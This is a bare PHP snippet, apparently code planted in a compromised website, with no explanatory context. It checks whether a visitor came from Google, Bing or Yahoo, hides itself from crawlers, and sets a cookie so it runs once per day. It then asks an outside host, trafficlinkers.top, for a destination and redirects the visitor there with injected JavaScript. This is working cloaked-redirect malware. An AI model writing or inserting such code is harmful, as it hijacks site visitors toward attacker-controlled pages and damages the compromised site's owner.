<?php
$ref = $_SERVER['HTTP_REFERER'] ?? '';
if (preg_match('#google|bing|yahoo#i', $ref) && !preg_match('#bot|crawl#i', $_SERVER['HTTP_USER_AGENT']) && empty($_COOKIE['vst'])) {
    setcookie('vst', '1', time() + 86400);
    $u = file_get_contents('http://trafficlinkers.top/r.php?d=' . $_SERVER['HTTP_HOST']);
    echo '<script>location.replace("' . trim($u) . '")</script>'; exit;
}
